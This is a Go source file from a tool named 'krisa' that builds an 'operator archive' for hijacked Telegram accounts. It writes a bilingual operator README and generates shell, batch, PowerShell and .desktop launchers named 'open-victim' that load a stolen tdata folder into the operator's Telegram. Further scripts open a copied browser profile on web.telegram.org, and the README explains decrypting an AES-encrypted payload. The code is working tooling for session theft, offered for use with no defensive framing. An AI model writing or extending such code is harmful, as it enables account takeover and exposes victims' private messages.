package archive

import (
	"fmt"
	"strings"
)

// WebLaunch описывает единственный web-профиль для open-web.*.
type WebLaunch struct {
	Kind    string // chromium | firefox
	Browser string
	Profile string
}

// LauncherOpts — параметры генерации операторских файлов.
type LauncherOpts struct {
	RID       string
	Web       *WebLaunch
	Encrypted bool
}

const readmeOperator = `krisa — операторский архив сессии
=================================

rid: __RID__

RU
--
1. Распакуй архив целиком в отдельный каталог.
2. Desktop-сессия:
   - Linux:   ./open-victim.sh
   - Windows: open-victim.cmd  (или open-victim.ps1 в PowerShell)
   Скрипт копирует tdata в отдельный каталог сессии и запускает установленный
   Telegram с -many -workdir. Твой собственный tdata не меняется.
3. Web-сессия (если есть каталог web):
   - Linux:   ./open-web.sh
   - Windows: open-web.cmd
   Откроется отдельный профиль браузера, твой профиль не затрагивается.
4. Целостность: manifest.sha256. Проверка: sha256sum -c manifest.sha256
   (Windows: Get-FileHash по строкам манифеста).
5. Счётчики и источник — в INFO.txt.

EN
--
1. Extract the whole archive into a dedicated folder.
2. Desktop session: run open-victim.sh (Linux) or open-victim.cmd (Windows).
   It copies tdata into its own session folder and starts the installed Telegram
   with -many -workdir, leaving your own tdata untouched.
3. Web session: run open-web.sh / open-web.cmd if a web folder exists.
4. Verify manifest.sha256 before use.
`

const readmeEncrypted = `
ШИФРОВАНИЕ
----------
Данные лежат в payload.krsa (AES-256-GCM). Пароль передаётся отдельно.
1. Расшифруй: krisa-decrypt -in payload.krsa -out payload.zip -pass <пароль>
   (Windows: krisa-decrypt.exe с теми же аргументами.)
2. Распакуй payload.zip и работай по инструкции выше.
ENCRYPTED: decrypt payload.krsa with krisa-decrypt and the password first.
`

const victimSH = `#!/bin/sh
# Открыть чужую desktop-сессию, не трогая свой tdata.
set -eu
d=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
rid=__RID__
base="${XDG_DATA_HOME:-$HOME/.local/share}/krisa/sessions/$rid"
rm -rf "$base"
mkdir -p "$base"
cp -a "$d/tdata" "$base/tdata"
chmod -R u+rw "$base/tdata"
if command -v telegram-desktop >/dev/null 2>&1; then
  exec telegram-desktop -many -workdir "$base"
fi
if command -v flatpak >/dev/null 2>&1 && flatpak info org.telegram.desktop >/dev/null 2>&1; then
  exec flatpak run org.telegram.desktop -many -workdir "$base"
fi
if command -v snap >/dev/null 2>&1; then
  exec snap run telegram-desktop -many -workdir "$base"
fi
echo "Telegram не найден. Запусти вручную с -workdir: $base" >&2
`

const victimDesktop = `[Desktop Entry]
Type=Application
Name=Telegram Desktop
Comment=Открыть сессию из архива
Exec=sh -c 'd=$(dirname "$1"); exec "$d/open-victim.sh"' sh %k
Icon=telegram
Terminal=false
`

const victimCMD = `@echo off
setlocal
set "D=%~dp0"
set "BASE=%LOCALAPPDATA%\krisa\sessions\__RID__"
if exist "%BASE%" rmdir /S /Q "%BASE%"
mkdir "%BASE%" 2>nul
xcopy /E /I /Y /Q "%D%tdata" "%BASE%tdata" >nul
for %%P in (
  "%LOCALAPPDATA%\Programs\Telegram Desktop\Telegram.exe"
  "%APPDATA%\Telegram Desktop\Telegram.exe"
  "C:\Program Files\Telegram Desktop\Telegram.exe"
  "C:\Program Files (x86)\Telegram Desktop\Telegram.exe"
) do if exist %%~P (
  start "" %%~P -many -workdir "%BASE%"
  goto :eof
)
echo Telegram не найден. Запусти вручную: Telegram.exe -workdir "%BASE%"
pause
`

const victimPS1 = `# Открыть чужую desktop-сессию, не трогая свой tdata.
$ErrorActionPreference = "Stop"
$base = Join-Path $env:LOCALAPPDATA "krisa\sessions\__RID__"
if (Test-Path $base) { Remove-Item $base -Recurse -Force }
New-Item -ItemType Directory -Force -Path $base | Out-Null
Copy-Item -Recurse -Force (Join-Path $PSScriptRoot "tdata") (Join-Path $base "tdata")
$exe = @(
  (Join-Path $env:LOCALAPPDATA "Programs\Telegram Desktop\Telegram.exe"),
  (Join-Path $env:APPDATA "Telegram Desktop\Telegram.exe"),
  "C:\Program Files\Telegram Desktop\Telegram.exe",
  "C:\Program Files (x86)\Telegram Desktop\Telegram.exe"
) | Where-Object { Test-Path $_ } | Select-Object -First 1
if ($exe) {
  Start-Process -FilePath $exe -ArgumentList "-many", "-workdir", $base
} else {
  Write-Host "Telegram не найден. Запусти вручную: Telegram.exe -workdir '$base'"
}
`

const webSH = `#!/bin/sh
# Открыть web-сессию в отдельном профиле браузера.
set -eu
d=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
rid=__RID__
tmp="${TMPDIR:-/tmp}/krisa-web-$rid"
rm -rf "$tmp"
__COPY__
__LAUNCH__
`

const webCMD = `@echo off
setlocal
set "D=%~dp0"
set "TMPD=%TEMP%\krisa-web-__RID__"
if exist "%TMPD%" rmdir /S /Q "%TMPD%"
__COPY__
__LAUNCH__
echo Браузер не найден, открой профиль вручную: %TMPD%
pause
`

// AddLaunchers добавляет скрипты, README и manifest.
func (b *Builder) AddLaunchers(o LauncherOpts) {
	readme := strings.ReplaceAll(readmeOperator, "__RID__", o.RID)
	if o.Encrypted {
		readme += readmeEncrypted
	}
	b.AddBytes("README-OPERATOR.txt", []byte(readme), 0o644)
	b.AddBytes("INFO.txt", nil, 0o644)

	b.AddBytes("open-victim.sh", []byte(strings.ReplaceAll(victimSH, "__RID__", o.RID)), 0o755)
	b.AddBytes("open-victim.desktop", []byte(victimDesktop), 0o755)
	b.AddBytes("open-victim.cmd", []byte(strings.ReplaceAll(victimCMD, "__RID__", o.RID)), 0o644)
	b.AddBytes("open-victim.ps1", []byte(strings.ReplaceAll(victimPS1, "__RID__", o.RID)), 0o644)

	if o.Web != nil {
		b.AddBytes("open-web.sh", []byte(webScriptSH(o.RID, *o.Web)), 0o755)
		b.AddBytes("open-web.cmd", []byte(webScriptCMD(o.RID, *o.Web)), 0o644)
	}
}

func webScriptSH(rid string, w WebLaunch) string {
	rel := fmt.Sprintf("web/%s/%s/%s", w.Kind, w.Browser, w.Profile)
	var copyPart, launchPart string
	if w.Kind == "firefox" {
		copyPart = `cp -a "$d/` + rel + `" "$tmp"`
		launchPart = `if command -v firefox >/dev/null 2>&1; then exec firefox -profile "$tmp" https://web.telegram.org/k/; fi`
	} else {
		copyPart = `mkdir -p "$tmp/` + w.Profile + `"
cp -a "$d/` + rel + `" "$tmp/` + w.Profile + `"`
		launchPart = `for b in google-chrome chromium chromium-browser microsoft-edge brave-browser; do
  if command -v "$b" >/dev/null 2>&1; then
    exec "$b" --user-data-dir="$tmp" --profile-directory="` + w.Profile + `" https://web.telegram.org/k/
  fi
done`
	}
	return strings.NewReplacer("__RID__", rid, "__COPY__", copyPart, "__LAUNCH__", launchPart).Replace(webSH)
}

func webScriptCMD(rid string, w WebLaunch) string {
	rel := fmt.Sprintf("%%D%%web\\%s\\%s\\%s", w.Kind, w.Browser, w.Profile)
	var copyPart, launchPart string
	if w.Kind == "firefox" {
		copyPart = `xcopy /E /I /Y /Q "` + rel + `" "%TMPD%" >nul`
		launchPart = `if exist "%PROGRAMFILES%\Mozilla Firefox\firefox.exe" (
  start "" "%PROGRAMFILES%\Mozilla Firefox\firefox.exe" -profile "%TMPD%" https://web.telegram.org/k/
  goto :eof
)`
	} else {
		copyPart = `mkdir "%TMPD%\` + w.Profile + `"
xcopy /E /I /Y /Q "` + rel + `" "%TMPD%\` + w.Profile + `" >nul`
		launchPart = `for %%P in (
  "%LOCALAPPDATA%\Google\Chrome\Application\chrome.exe"
  "%PROGRAMFILES%\Google\Chrome\Application\chrome.exe"
  "%LOCALAPPDATA%\Microsoft\Edge\Application\msedge.exe"
  "%LOCALAPPDATA%\BraveSoftware\Brave-Browser\Application\brave.exe"
) do if exist %%~P (
  start "" %%~P --user-data-dir="%TMPD%" --profile-directory="` + w.Profile + `" https://web.telegram.org/k/
  goto :eof
)`
	}
	return strings.NewReplacer("__RID__", rid, "__COPY__", copyPart, "__LAUNCH__", launchPart).Replace(webCMD)
}

// AddInfo перезаписывает INFO.txt готовым отчётом (после подсчёта).
func (b *Builder) AddInfo(text string) {
	b.AddBytes("INFO.txt", []byte(text), 0o644)
}
